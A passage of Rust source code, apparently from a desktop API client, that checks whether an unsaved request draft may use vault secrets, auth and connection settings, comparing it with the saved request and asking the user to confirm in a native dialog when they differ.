//! Vault-backed authority of a request draft from the webview.
//!
//! A send, an interactive session and an OAuth sign-in may carry an unsaved
//! draft of the request (`SendInput::spec`). Its context resolves the
//! workspace's vault secrets, secret variables and inherited auth in the
//! backend, as a saved request's does; nothing secret is returned to the
//! webview. What the webview chooses is where they go. So a draft that
//! carries any of them ([`carries_vault_authority`]) is used only where its
//! saved request would use them: the same destination origin and the same
//! request authority (an explicit Host or `:authority`, else the URL's),
//! with the same effective auth, the same MASQUE route and TLS choices, and
//! the same connection settings (proxy, TLS profile and verification, DNS
//! overrides, redirects and the rest, see [`Binding`]). The backend works
//! these out from the very context it then executes, resolving and parsing
//! the URL and the Host as the engine does on every send.
//!
//! A part that a per-send value reaches (`{{$randomFrom …}}`, `{{$counter}}`,
//! `{{$randomInt}}`, `{{$uuid}}`, a timestamp, directly or through a
//! variable) is not known before sending: every send, and every check, draws
//! it again, so the value checked need not be the value sent. Such a part
//! matches nothing, and the draft is asked about. A per-send value in the
//! path or query changes none of these parts.
//!
//! A draft without a saved request, or one that differs there, is used only
//! once the user confirms it in a native dialog that names the destination
//! first, then the workspace and what differs from the saved request (see
//! `crate::presence`). Each confirmation authorizes one send, session or
//! sign-in, of the context it was asked about. A draft that carries no
//! vault-backed authority is not asked about, so local and private APIs keep
//! working.

use crate::commands::{CANCELED, R, e};
use crate::presence::{Presence, Prompt, confirm, shown, shown_whole};
use crate::state::DesktopState;
use anvil_app::App;
use anvil_app::exec::SendOptions;
use anvil_domain::Id;
use anvil_domain::auth::{AuthConfig, KeyLocation};
use anvil_domain::proxy_protocol::DatagramAuthSpec;
use anvil_domain::request::{Protocol, RequestSpec, WsBootstrap};
use anvil_domain::secret::SensitiveValue;
use anvil_domain::settings::{EffectiveSettings, HttpVersionPolicy, ResolverMode};
use anvil_domain::tls::{
    ClientIdentity, HboneOptions, HostBinding, ProxyKind, ProxyProfile, ServerSpiffeIdentity, TlsMinVersion, TlsProfile,
};
use anvil_engine::ExecutionOutput;
use anvil_engine::context::ExecutionContext;
use anvil_engine::prepare::{
    Target, parse_target, preflight_authority, preflight_host_fields_as_sent, preflight_host_header, split_origin,
};
use anvil_engine::vars::{DEFERRED_SECRET_VALUE, Resolver, VarEntry, is_deferred_secret, mask_dynamic};
use anvil_transport::recorder::EventCtx;
use serde_json::Value;
use std::collections::BTreeMap;
use std::fmt;
use std::sync::Arc;
use tokio_util::sync::CancellationToken;

/// What a per-send value stands in as while the backend resolves what every
/// send resolves. It holds no URL delimiter, so it stays inside the part of
/// a URL it reaches.
const PER_SEND: &str = "anvil-per-send-value";

/// How the dialog names a part of a request the backend cannot work out
/// before sending.
const UNKNOWN: &str = "one Anvil cannot work out before sending";

/// How the dialog names the destination of a request whose URL is blank
/// (as a new request is saved).
const NO_URL: &str = "none, the request has no URL";
/// The line for a request authority not known before sending.
const UNKNOWN_AUTHORITY: &str = "Request authority: one Anvil cannot work out before sending";
/// The line for a saved request whose authority is not known before
/// sending.
const SAVED_UNKNOWN_AUTHORITY: &str = "Request authority: the saved request's is one Anvil cannot work out before sending";
/// The line for an OAuth endpoint not known before sending.
const UNKNOWN_OAUTH: &str = "OAuth endpoint: one Anvil cannot work out before sending";

/// The OAuth line when the draft's endpoints are known and the saved
/// request's are not: they cannot be compared.
const SAVED_UNKNOWN_OAUTH: &str = "OAuth endpoint: the saved request's is one Anvil cannot work out before sending";

/// Whether `ctx` carries anything from the workspace's vault or its secret
/// settings: auth in effect (the request's own or inherited), a secret
/// variable in any scope it resolves, a vault reference in the spec or in
/// the TLS, proxy or integration profile its settings select, a client
/// identity in a selected TLS profile, or a vault-backed diagnostic lookup
/// that a response from its destination starts (the Ferrum gateway profile
/// the destination matches, see [`starts_vault_lookup`]).
pub(crate) fn carries_vault_authority(ctx: &ExecutionContext) -> bool {
    if starts_vault_lookup(ctx) {
        return true;
    }
    if !matches!(ctx.effective_auth().1, AuthConfig::None) {
        return true;
    }
    if ctx.var_layers.iter().any(|l| l.vars.iter().any(|v| v.secret)) {
        return true;
    }
    let settings = anvil_engine::settings::resolve(&ctx.settings_layers);
    let proxy = settings.proxy_profile_id.and_then(|id| ctx.proxy_profiles.iter().find(|p| p.id == id));
    let selected = [settings.tls_profile_id, proxy.and_then(|p| p.tls_profile_id)];
    let tls: Vec<_> = ctx.tls_profiles.iter().filter(|p| selected.contains(&Some(p.id))).collect();
    if tls.iter().any(|p| p.client_identity.is_some()) {
        return true;
    }
    let integration = settings.integration_profile_id.and_then(|id| ctx.integrations.iter().find(|i| i.id == id));
    let parts =
        [serde_json::to_value(&ctx.spec), serde_json::to_value(&tls), serde_json::to_value(proxy), serde_json::to_value(integration)];
    // A part that does not serialize is taken to carry one.
    parts.iter().any(|p| match p {
        Ok(v) => names_a_secret(v),
        Err(_) => true,
    })
}

/// Whether a response from the destination of `ctx` may start a diagnostic
/// reference lookup (G01) that sends a vault secret: the engine picks the
/// Ferrum gateway profile by the destination host, not by the settings, and
/// sends the profile's credential to its admin URL. A destination that is
/// not known before sending is taken to match when any profile has such a
/// lookup. (A credential template reaches the vault only through a secret
/// variable, which [`carries_vault_authority`] already counts.) The engine
/// starts a lookup only when the request's own destination matches the same
/// profile as the origin of the final response, so a redirect cannot start
/// one this does not see.
fn starts_vault_lookup(ctx: &ExecutionContext) -> bool {
    lookup_destination(ctx, Credential::Vault).is_some()
}

/// Which gateway lookup credentials [`lookup_destination`] counts.
#[derive(Clone, Copy, PartialEq, Eq)]
enum Credential {
    /// A vault secret only.
    Vault,
    /// A vault secret, or a template that resolves through the request's
    /// variables (secret ones included).
    VaultOrTemplate,
}

impl Credential {
    fn counts(self, access: &anvil_domain::integration::DiagnosticDetailAccess) -> bool {
        match &access.credential {
            SensitiveValue::Secret { .. } => true,
            SensitiveValue::Template { value } => self == Credential::VaultOrTemplate && value.contains("{{"),
        }
    }
}

/// The HTTP peer whose final response head may start a gateway lookup for
/// `ctx`: the request's own destination, or for UDP through a MASQUE proxy
/// the proxy. `Some(None)` when it is not known before sending, `None` when
/// the exchange has no HTTP response head at all (raw TCP, and UDP or DTLS
/// without MASQUE). WebSocket, gRPC, SSE and MCP exchanges have one.
fn lookup_peer(ctx: &ExecutionContext, r: &Resolver) -> Option<Option<Target>> {
    match ctx.spec.protocol {
        Protocol::Tcp => None,
        Protocol::Udp => {
            let masque = ctx.spec.udp.as_ref().and_then(|u| u.masque.as_ref())?;
            Some(fixed_target(r, &masque.proxy_url, "udp.masque.proxy_url", &["https", "http"]))
        }
        Protocol::Http | Protocol::WebSocket | Protocol::Grpc | Protocol::Sse | Protocol::Mcp => Some(url_target(ctx, r)),
    }
}

/// Where a gateway diagnostic lookup started by a response to `ctx` would
/// send a credential that `which` counts: `Some(Some(admin origins))`, of
/// every profile the destination matches (the engine uses the first, and
/// which one is first changes when a profile is saved or deleted),
/// `Some(None)` when the destination is not known before sending while a
/// profile with such a lookup exists, `None` when no such lookup can start.
/// Each admin origin is shown whole ([`admin_origin`]); an admin URL that
/// does not parse (the engine then sends nothing) is named as such.
fn lookup_destination(ctx: &ExecutionContext, which: Credential) -> Option<Option<Vec<String>>> {
    let any = ctx.integrations.iter().any(|i| {
        let anvil_domain::integration::IntegrationKind::FerrumGateway { detail, .. } = &i.kind;
        detail.as_ref().is_some_and(|access| which.counts(access))
    });
    if !any {
        return None;
    }
    match lookup_peer(ctx, &fixed_resolver(ctx))? {
        Some(target) => {
            let mut origins: Vec<String> = Vec::new();
            for access in anvil_engine::http_exec::diagnostic_lookups_for(ctx, &target) {
                if !which.counts(access) {
                    continue;
                }
                let origin = admin_origin(&access.base_url).unwrap_or_else(|| "one that is not a valid URL".into());
                if !origins.contains(&origin) {
                    origins.push(origin);
                }
            }
            (!origins.is_empty()).then_some(Some(origins))
        }
        None => Some(None),
    }
}

/// The admin URL of a gateway lookup as a native dialog shows it: the
/// parsed `scheme://host:port` the engine connects to, and the path its
/// lookups go under (the engine keeps it as a prefix), whole (a long host
/// keeps its registrable domain), without control or format characters.
/// `None` when it does not parse as the engine parses it, or has a query (the
/// engine refuses to look anything up there).
pub(crate) fn admin_origin(base_url: &str) -> Option<String> {
    let target = parse_target(base_url, &["https", "http"], &mut Vec::new()).ok()?;
    if !target.query.is_empty() {
        return None;
    }
    Some(shown_whole(&format!("{}{}", origin_of(&target), target.path.trim_end_matches('/'))))
}

/// The prompt line for a gateway diagnostic lookup the draft can start: one
/// that sends a vault secret, or a credential template that resolves
/// through the draft's variables.
fn lookup_line(ctx: &ExecutionContext) -> Option<String> {
    lookup_destination(ctx, Credential::VaultOrTemplate).map(|origins| match origins {
        Some(origins) if origins.len() == 1 => format!(
            "Gateway diagnostic lookup: a gateway error from this destination makes Anvil send the gateway profile's lookup credential (a vault secret, or a value resolved from this request's variables) to the admin URL {}",
            origins[0]
        ),
        Some(origins) => format!(
            "Gateway diagnostic lookup: several gateway profiles cover this destination; a gateway error from it makes Anvil send one profile's lookup credential (a vault secret, or a value resolved from this request's variables) to its admin URL, one of {}",
            origins.join(", ")
        ),
        None => "Gateway diagnostic lookup: the destination is not known before sending, and a gateway error from a host of a gateway profile makes Anvil send that profile's lookup credential (a vault secret, or a value resolved from this request's variables) to its admin URL".into(),
    })
}

/// Take every gateway diagnostic lookup out of `ctx`, for a use of it that
/// never runs one (an interactive session, an OAuth sign-in): then nothing
/// counts a lookup it cannot start ([`carries_vault_authority`]), and the
/// context it runs cannot start one either.
pub(crate) fn without_lookups(ctx: &mut ExecutionContext) {
    for i in &mut ctx.integrations {
        let anvil_domain::integration::IntegrationKind::FerrumGateway { detail, .. } = &mut i.kind;
        *detail = None;
    }
}

/// Whether `v` holds a vault reference (`SensitiveValue::Secret`).
pub(crate) fn names_a_secret(v: &Value) -> bool {
    match v {
        Value::Object(o) => {
            let is_ref = o.get("kind").and_then(Value::as_str) == Some("secret") && o.contains_key("secret");
            is_ref || o.values().any(names_a_secret)
        }
        Value::Array(a) => a.iter().any(names_a_secret),
        _ => false,
    }
}

/// A resolver for what every send of `ctx` resolves the same way: its
/// variables, with each per-send value masked as [`PER_SEND`], also one
/// reached through another variable's value.
fn fixed_resolver(ctx: &ExecutionContext) -> Resolver {
    let mut layers = ctx.var_layers.clone();
    for v in layers.iter_mut().flat_map(|l| l.vars.iter_mut()) {
        v.value = mask_dynamic(&v.value, PER_SEND);
    }
    Resolver::new(layers, None)
}

/// `template` as every send resolves it; `None` when a per-send value
/// reaches it, or it does not resolve.
fn fixed(r: &Resolver, template: &str, field: &str) -> Option<String> {
    let resolved = r.resolve(&mask_dynamic(template, PER_SEND), field).ok()?;
    (!resolved.contains(PER_SEND)).then_some(resolved)
}

/// Whether the already-resolved URL prefix `acc` already fixes the scheme and
/// authority that [`parse_target`] will extract, regardless of any suffix that
/// follows.
fn origin_complete(acc: &str) -> bool {
    let s = acc.trim_start();
    if s.is_empty() {
        return false;
    }
    let split = split_origin(s);
    if !split.scheme.is_empty() {
        split.scheme.len() + 3 + split.authority.len() < s.len()
    } else {
        split.authority.len() < s.len() && !s.ends_with(":/")
    }
}

/// Resolve enough of `template` (with per-send dynamic helpers masked as
/// [`PER_SEND`]) to determine its scheme and authority as [`parse_target`] sees
/// them. Unresolved variables that appear only in the path, query or fragment
/// after the origin is already fixed do not obscure the origin; any variable in
/// or before the origin still resolves (or fails closed with `None`).
fn resolve_url_origin(r: &Resolver, template: &str, field: &str) -> Option<String> {
    let masked = mask_dynamic(template, PER_SEND);
    let mut acc = String::with_capacity(masked.len());
    let mut rest = masked.as_str();
    while !rest.is_empty() {
        let Some(open) = rest.find("{{") else {
            acc.push_str(rest);
            break;
        };
        if open > 0 {
            acc.push_str(&rest[..open]);
            if origin_complete(&acc) {
                return Some(acc);
            }
        }
        let after = &rest[open + 2..];
        let Some(close) = after.find("}}") else {
            // Unterminated braces are literal text, matching `Resolver::resolve`.
            acc.push_str(&rest[open..]);
            break;
        };
        let token = &rest[open..open + 2 + close + 2];
        let resolved = r.resolve(token, field).ok()?;
        acc.push_str(&resolved);
        rest = &after[close + 2..];
        if origin_complete(&acc) {
            return Some(acc);
        }
    }
    Some(acc)
}

/// The target the engine parses the URL `template` into for `schemes`;
/// `None` when a per-send value reaches its scheme, host or port, or its
/// origin does not resolve or parse.
fn fixed_target(r: &Resolver, template: &str, field: &str, schemes: &[&str]) -> Option<Target> {
    let url = resolve_url_origin(r, template, field)?;
    let target = parse_target(&url, schemes, &mut Vec::new()).ok()?;
    (!target.scheme.contains(PER_SEND) && !target.authority.contains(PER_SEND)).then_some(target)
}

/// The target of the request URL of `ctx` (see [`fixed_target`]).
fn url_target(ctx: &ExecutionContext, r: &Resolver) -> Option<Target> {
    fixed_target(r, &ctx.spec.url, "url", anvil_load::protocol::send_schemes(ctx.spec.protocol))
}

/// Like [`url_target`], keeping [`PER_SEND`] stand-ins in place so a scope
/// mutation that alters a variable beside a per-send helper is still detected.
fn masked_url_target(ctx: &ExecutionContext, r: &Resolver) -> Option<Target> {
    let url = resolve_url_origin(r, &ctx.spec.url, "url")?;
    parse_target(&url, anvil_load::protocol::send_schemes(ctx.spec.protocol), &mut Vec::new()).ok()
}

/// `scheme://host:port` of `t`, with the port always written.
fn origin_of(t: &Target) -> String {
    let host = if t.host.contains(':') { format!("[{}]", t.host) } else { t.host.to_ascii_lowercase() };
    format!("{}://{host}:{}", t.scheme, t.port)
}

/// The MASQUE proxy origin and routing template of a UDP request that
/// tunnels through one; `Some(None)` for any other request, `None` when a
/// per-send value reaches either.
fn masque_route(ctx: &ExecutionContext, r: &Resolver) -> Option<Option<(String, String)>> {
    let masque = ctx.spec.udp.as_ref().and_then(|u| u.masque.as_ref()).filter(|_| ctx.spec.protocol == Protocol::Udp);
    let Some(m) = masque else { return Some(None) };
    let proxy = fixed_target(r, &m.proxy_url, "udp.masque.proxy_url", &["https", "http"])?;
    Some(Some((origin_of(&proxy), fixed(r, &m.uri_template, "udp.masque.uri_template")?)))
}

/// Like [`masque_route`], keeping [`PER_SEND`] stand-ins in place.
fn masked_masque_route(ctx: &ExecutionContext, r: &Resolver) -> Option<Option<(String, String)>> {
    let masque = ctx.spec.udp.as_ref().and_then(|u| u.masque.as_ref()).filter(|_| ctx.spec.protocol == Protocol::Udp);
    let Some(m) = masque else { return Some(None) };
    let url = resolve_url_origin(r, &m.proxy_url, "udp.masque.proxy_url")?;
    let proxy = parse_target(&url, &["https", "http"], &mut Vec::new()).ok()?;
    let template = r.resolve(&mask_dynamic(&m.uri_template, PER_SEND), "udp.masque.uri_template").ok()?;
    Some(Some((origin_of(&proxy), template)))
}

/// A compared string that never prints its contents in `Debug` output.
#[derive(Clone, PartialEq, Eq)]
struct RedactedSecret(String);

type OAuthEndpoints = Vec<(Option<RedactedSecret>, Option<RedactedSecret>)>;

impl fmt::Debug for RedactedSecret {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str("<redacted>")
    }
}

/// Behavioral fields of a [`TlsProfile`] (excluding display name and
/// timestamps), so renaming a profile does not alter a binding while any
/// security-relevant edit does.
#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) struct TlsBinding {
    id: Id,
    workspace_id: Id,
    verify: bool,
    use_system_roots: bool,
    extra_roots_pem: Vec<String>,
    client_identity: Option<ClientIdentity>,
    bindings: Vec<HostBinding>,
    min_version: TlsMinVersion,
    server_name_override: Option<String>,
    server_spiffe: Option<ServerSpiffeIdentity>,
}

impl TlsBinding {
    pub(crate) fn of(p: &TlsProfile) -> Self {
        TlsBinding {
            id: p.id,
            workspace_id: p.workspace_id,
            verify: p.verify,
            use_system_roots: p.use_system_roots,
            extra_roots_pem: p.extra_roots_pem.clone(),
            client_identity: p.client_identity.clone(),
            bindings: p.bindings.clone(),
            min_version: p.min_version,
            server_name_override: p.server_name_override.clone(),
            server_spiffe: p.server_spiffe.clone(),
        }
    }
}

/// Behavioral fields of a [`ProxyProfile`] (excluding display name and
/// timestamps), so renaming a profile does not alter a binding while any
/// routing or credential edit does.
#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) struct ProxyBinding {
    id: Id,
    workspace_id: Id,
    kind: ProxyKind,
    address: String,
    username: Option<String>,
    password: Option<SensitiveValue>,
    no_proxy: String,
    tls_profile_id: Option<Id>,
    hbone: Option<HboneOptions>,
}

impl ProxyBinding {
    pub(crate) fn of(p: &ProxyProfile) -> Self {
        ProxyBinding {
            id: p.id,
            workspace_id: p.workspace_id,
            kind: p.kind,
            address: p.address.clone(),
            username: p.username.clone(),
            password: p.password.clone(),
            no_proxy: p.no_proxy.clone(),
            tls_profile_id: p.tls_profile_id,
            hbone: p.hbone.clone(),
        }
    }
}

/// Which layer supplied the effective auth, as [`effective_auth_binding`]
/// gives it: the request's own, the workspace's, or a folder's.
const OWN_AUTH: usize = usize::MAX;
const WORKSPACE_AUTH: usize = 0;
const FOLDER_AUTH: usize = 1;

/// Effective auth and the kind of layer that supplied it: the request's own
/// ([`OWN_AUTH`], always the last layer), the workspace's
/// ([`WORKSPACE_AUTH`]) or a folder's ([`FOLDER_AUTH`]). Neither a folder's
/// display name nor its depth counts, so renaming a folder or moving a
/// request or folder (with the folders whose auth it inherits) does not alter
/// a binding; the auth itself does, and an OAuth token cache is bound to the
/// folder that owns it.
fn effective_auth_binding(ctx: &ExecutionContext) -> (Option<usize>, AuthConfig) {
    let last = ctx.auth_layers.len().saturating_sub(1);
    for (index, (label, auth)) in ctx.auth_layers.iter().enumerate().rev() {
        if !matches!(auth, AuthConfig::Inherit) {
            let source = if index == last {
                OWN_AUTH
            } else if index == 0 && label == "workspace" {
                WORKSPACE_AUTH
            } else {
                FOLDER_AUTH
            };
            return (Some(source), auth.clone());
        }
    }
    (None, AuthConfig::None)
}

/// Resolved OAuth token and authorization endpoints for `auth`, both fixed
/// (`None` when dynamic or unresolvable) and masked (keeping `PER_SEND`).
fn collect_oauth_endpoints(auth: &AuthConfig, r: &Resolver, fixed_out: &mut OAuthEndpoints, masked_out: &mut OAuthEndpoints) {
    match auth {
        AuthConfig::OAuth2 { config } => {
            let resolve_pair = |raw: &str, field: &str| -> (Option<RedactedSecret>, Option<RedactedSecret>) {
                if raw.trim().is_empty() {
                    return (Some(RedactedSecret(String::new())), Some(RedactedSecret(String::new())));
                }
                let f = fixed(r, raw, field).map(RedactedSecret);
                let m = r.resolve(&mask_dynamic(raw, PER_SEND), field).ok().map(RedactedSecret);
                (f, m)
            };
            let (ft, mt) = resolve_pair(&config.token_url, "auth.token_url");
            let (fa, ma) = resolve_pair(&config.authorization_url, "auth.authorization_url");
            fixed_out.push((ft, fa));
            masked_out.push((mt, ma));
        }
        AuthConfig::Multi { profiles } => {
            for p in profiles {
                collect_oauth_endpoints(p, r, fixed_out, masked_out);
            }
        }
        _ => {}
    }
}

/// Winning enabled variable entry for `name` (last layer, last entry wins,
/// matching `Resolver::lookup`).
fn winning_var<'a>(ctx: &'a ExecutionContext, name: &str) -> Option<(usize, usize, &'a VarEntry)> {
    for (li, layer) in ctx.var_layers.iter().enumerate().rev() {
        if let Some((vi, v)) = layer.vars.iter().enumerate().rev().find(|(_, v)| v.name == name) {
            return Some((li, vi, v));
        }
    }
    None
}

/// Every winning variable in `ctx.var_layers` that is itself secret or
/// transitively expands a secret variable.
fn secret_vars_of(ctx: &ExecutionContext) -> BTreeMap<String, RedactedSecret> {
    let mut winning: BTreeMap<&str, (usize, usize, &VarEntry)> = BTreeMap::new();
    for (li, layer) in ctx.var_layers.iter().enumerate() {
        for (vi, v) in layer.vars.iter().enumerate() {
            winning.insert(v.name.as_str(), (li, vi, v));
        }
    }
    let mut out = BTreeMap::new();
    for (name, (li, vi, entry)) in winning {
        if entry.secret {
            let repr = if entry.value == DEFERRED_SECRET_VALUE {
                ctx.secrets.variable_secret(li, vi).map(|r| format!("ref:{}", r.id)).unwrap_or_else(|| "deferred".into())
            } else {
                format!("val:{}", entry.value)
            };
            out.insert(name.to_string(), RedactedSecret(repr));
        } else if entry.value.contains("{{") {
            let probe = fixed_resolver(ctx);
            let touches_secret = match probe.resolve(&mask_dynamic(&entry.value, PER_SEND), "var") {
                Ok(_) => !probe.used_secrets.lock().is_empty(),
                Err(failure) => is_deferred_secret(&failure) || !probe.used_secrets.lock().is_empty(),
            };
            if touches_secret {
                out.insert(name.to_string(), RedactedSecret(format!("tpl:{}", entry.value)));
            }
        }
    }
    out
}

/// Whether every secret variable in `after` was already bound to the exact
/// same value/reference in `before`. Removing or disabling a secret variable
/// leaves `after` a subset of `before`; adding, changing, enabling or
/// unmasking one does not.
fn secret_vars_subset(after: &BTreeMap<String, RedactedSecret>, before: &BTreeMap<String, RedactedSecret>) -> bool {
    after.iter().all(|(k, v)| before.get(k) == Some(v))
}

/// Winning raw templates of variables touched by `r` when a per-send dynamic
/// helper or unresolved template prevented a fixed binding part.
fn touched_var_templates(ctx: &ExecutionContext, r: &Resolver) -> Vec<(String, RedactedSecret)> {
    let used = r.used.lock();
    let mut out = BTreeMap::new();
    for (name, _) in used.iter() {
        if let Some((_, _, entry)) = winning_var(ctx, name) {
            out.insert(name.clone(), RedactedSecret(entry.value.clone()));
        }
    }
    out.into_iter().collect()
}

/// Where, and how, a context uses what it carries, as the engine works it
/// out from that context on every send: the destination origin, the
/// authority the request names (its first explicit Host, or an auth-written
/// one, else the URL's), the MASQUE route of a UDP request, the TLS choices
/// of its protocol (gRPC plaintext, TCP TLS, UDP DTLS), the auth in effect
/// and its resolved OAuth endpoints, the effective connection settings, the
/// behavioral contents of its selected TLS and proxy profiles, any UDP PROXY
/// protocol authentication, and the secret variables in scope. `None` marks a
/// part a per-send value reaches, or one that does not resolve: it is not
/// known before sending.
#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) struct Binding {
    origin: Option<String>,
    authority: Option<String>,
    /// Where the authority comes from, for the dialog's wording only.
    source: AuthoritySource,
    masque: Option<Option<(String, String)>>,
    transport: [Option<bool>; 3],
    auth: (Option<usize>, AuthConfig),
    oauth_endpoints: OAuthEndpoints,
    settings: EffectiveSettings,
    proxy: Option<ProxyBinding>,
    tls: Option<TlsBinding>,
    proxy_tls: Option<TlsBinding>,
    datagram_auth: Option<DatagramAuthSpec>,
    secret_vars: BTreeMap<String, RedactedSecret>,
    masked_origin: Option<String>,
    masked_authority: Option<String>,
    masked_masque: Option<Option<(String, String)>>,
    masked_oauth: OAuthEndpoints,
    dynamic_vars: Vec<(String, RedactedSecret)>,
}

/// See [`Binding::match_key`].
pub(crate) type MatchKey = (Option<String>, Option<String>, Option<String>, Option<String>, [Option<bool>; 3], Option<usize>);

/// Where a request's authority comes from, as the dialog words it. It changes
/// nothing the request does beyond [`Binding::authority`], so it never makes
/// two bindings differ: a confirmation's fingerprint compares what is sent.
#[derive(Debug, Clone)]
struct AuthoritySource {
    /// The Host header the request sends, from a header or an API key that
    /// writes one, known even when the URL is not: `Some(None)` for none,
    /// `None` when it is not known before sending. Never printed.
    host: Option<Option<RedactedSecret>>,
    /// The configured Host fields after the first, in order (whether the
    /// transport sends any is not known here): `None` where one is not
    /// known before sending; `None` in all when which field is first is not
    /// known before sending (a first Host whose value is not known still
    /// leaves them known). Never printed.
    later_hosts: Option<Vec<Option<RedactedSecret>>>,
    /// Whether the transport is known to send no configured later Host field
    /// (gRPC, which writes its one Host or `:authority` from the first; an
    /// HTTP, MCP or event-stream request forced to HTTP/2 or HTTP/3, and a
    /// WebSocket over extended CONNECT, which send the authority alone; raw
    /// TCP and UDP, which send no headers), so no later one can go on the
    /// wire.
    later_hosts_dropped: bool,
}

impl PartialEq for AuthoritySource {
    fn eq(&self, _: &Self) -> bool {
        true
    }
}

impl Eq for AuthoritySource {}

/// A context's secrets as the binding's own lookups read them, each vault
/// value they read kept for the dialog's wording ([`ReadAlready`]).
struct ReadByBinding {
    inner: Arc<dyn anvil_engine::context::SecretResolver>,
    read: std::sync::Mutex<std::collections::HashMap<Id, Result<zeroize::Zeroizing<String>, String>>>,
}

impl anvil_engine::context::SecretResolver for ReadByBinding {
    fn resolve(&self, r: &anvil_domain::secret::SecretRef) -> Result<zeroize::Zeroizing<String>, String> {
        let value = self.inner.resolve(r);
        self.read.lock().unwrap_or_else(|e| e.into_inner()).insert(r.id, value.clone());
        value
    }
    fn validate_context(&self) -> Result<(), String> {
        self.inner.validate_context()
    }
    fn variable_secret(&self, layer: usize, variable: usize) -> Option<anvil_domain::secret::SecretRef> {
        self.inner.variable_secret(layer, variable)
    }
}

/// A context's secrets as the dialog's wording reads them: only the vault
/// values the binding's own lookups already read ([`ReadByBinding`]); any
/// other lookup fails, so what depends on it is not known, and the wording
/// is never the first to read a vault value (one an OAuth endpoint's policy
/// check must come before). Everything else is the context's own.
struct ReadAlready(Arc<ReadByBinding>);

impl anvil_engine::context::SecretResolver for ReadAlready {
    fn resolve(&self, r: &anvil_domain::secret::SecretRef) -> Result<zeroize::Zeroizing<String>, String> {
        let read = self.0.read.lock().unwrap_or_else(|e| e.into_inner());
        read.get(&r.id).cloned().unwrap_or_else(|| Err("not read for the dialog's wording".into()))
    }
    fn validate_context(&self) -> Result<(), String> {
        self.0.inner.validate_context()
    }
    fn variable_secret(&self, layer: usize, variable: usize) -> Option<anvil_domain::secret::SecretRef> {
        self.0.inner.variable_secret(layer, variable)
    }
}

impl Binding {
    /// Where it connects (`scheme://host:port`), when known before sending.
    /// Two bindings that match one another always have the same.
    pub(crate) fn origin(&self) -> Option<&str> {
        self.origin.as_deref()
    }

    pub(crate) fn of(ctx: &ExecutionContext) -> Binding {
        let r = fixed_resolver(ctx);
        let target = url_target(ctx, &r);
        let origin = target.as_ref().map(origin_of);
        // The authority lookups below read the vault through `recorded`, so
        // the wording can reuse what they read and nothing more.
        let recorded = Arc::new(ReadByBinding { inner: ctx.secrets.clone(), read: Default::default() });
        let mut lookups = ctx.clone();
        lookups.secrets = recorded.clone();
        // With a known URL the authority depends on the Host header, so its
        // lookup is part of the binding, conservatively: any Host input not
        // known before sending leaves it unknown. The dialog reads the Host
        // for its wording only, as the send path settles it (an API key's
        // known Host replaces a configured one not known), through a
        // resolver of its own, so the variables it reads add nothing to what
        // the binding depends on (and to what a save must confirm).
        let authority = target.as_ref().and_then(|t| {
            preflight_host_header(&lookups, |template, field| fixed(&r, template, field))
                .map(|host| host.unwrap_or_else(|| t.authority.clone()))
        });
        let masque = masque_route(ctx, &r);
        let auth = effective_auth_binding(ctx);
        let mut oauth_endpoints = Vec::new();
        let mut masked_oauth = Vec::new();
        collect_oauth_endpoints(&auth.1, &r, &mut oauth_endpoints, &mut masked_oauth);

        let masked_target = if origin.is_some() && authority.is_some() { target } else { masked_url_target(ctx, &r) };
        let masked_origin = origin.clone().or_else(|| masked_target.as_ref().map(origin_of));
        let masked_authority = authority.clone().or_else(|| {
            masked_target
                .as_ref()
                .and_then(|t| preflight_authority(&lookups, t, |template, field| r.resolve(&mask_dynamic(template, PER_SEND), field).ok()))
        });
        // Raw TCP and UDP send no headers: whatever Host the request
        // configures, the dialog names none. The binding still compares
        // `authority` as before. The wording reads only the vault values the
        // lookups above read (with a fixed URL, or with per-send stand-ins):
        // otherwise (no URL that parses, or a header that stopped both
        // first) it would be the first to read one, and an API key that
        // writes the Host may share a vault reference with an OAuth
        // credential whose endpoint must pass its policy check before any
        // alias of it is read. A Host such a key writes from a value not
        // read is then not known; configured Host headers still are.
        let fields = if matches!(ctx.spec.protocol, Protocol::Tcp | Protocol::Udp) {
            Some(vec![])
        } else {
            let words = fixed_resolver(ctx);
            lookups.secrets = Arc::new(ReadAlready(recorded));
            preflight_host_fields_as_sent(&lookups, |template, field| fixed(&words, template, field))
        };
        // The first field is the Host (`None` when its value is not known
        // before sending); the rest are known in order whatever the first's
        // value, unless which field is first is not known.
        let (host, later_hosts) = match fields {
            None => (None, None),
            Some(fields) => {
                let mut fields = fields.into_iter().map(|v| v.map(RedactedSecret));
                match fields.next() {
                    None => (Some(None), Some(Vec::new())),
                    Some(first) => (first.map(Some), Some(fields.collect())),
                }
            }
        };
        let masked_masque = masque.clone().or_else(|| masked_masque_route(ctx, &r));

        let oauth_known = oauth_endpoints.iter().all(|(t, a)| t.is_some() && a.is_some());
        let dynamic_vars = if origin.is_none() || authority.is_none() || masque.is_none() || !oauth_known {
            touched_var_templates(ctx, &r)
        } else {
            Vec::new()
        };

        let mut settings = anvil_engine::settings::resolve(&ctx.settings_layers);
        // Where a setting comes from changes nothing it does.
        settings.sources.clear();
        let proxy_profile = settings.proxy_profile_id.and_then(|id| ctx.proxy_profiles.iter().find(|p| p.id == id));
        let tls_profile = settings.tls_profile_id.and_then(|id| ctx.tls_profiles.iter().find(|p| p.id == id));
        let proxy_tls_profile = proxy_profile.and_then(|p| p.tls_profile_id).and_then(|id| ctx.tls_profiles.iter().find(|t| t.id == id));
        let spec = &ctx.spec;
        let datagram_auth = spec
            .udp
            .as_ref()
            .filter(|_| spec.protocol == Protocol::Udp)
            .and_then(|u| u.proxy_protocol.as_ref())
            .and_then(|p| p.authentication.clone());
        Binding {
            origin,
            authority,
            source: AuthoritySource {
                host,
                later_hosts,
                later_hosts_dropped: match spec.protocol {
                    // Every gRPC wire sends one Host (gRPC-Web over
                    // HTTP/1.1) or `:authority`, from the first Host field,
                    // and drops each configured one.
                    Protocol::Grpc => true,
                    // HTTP (and MCP, sent as HTTP) and an event stream forced
                    // to HTTP/2 or HTTP/3 send the authority alone.
                    Protocol::Http | Protocol::Mcp | Protocol::Sse => matches!(
                        settings.http_version,
                        HttpVersionPolicy::Http2Only | HttpVersionPolicy::H2c | HttpVersionPolicy::Http3Only
                    ),
                    // A WebSocket's bootstrap is explicit: extended CONNECT
                    // (HTTP/2 or HTTP/3) sends the authority alone, an
                    // HTTP/1.1 Upgrade every configured Host.
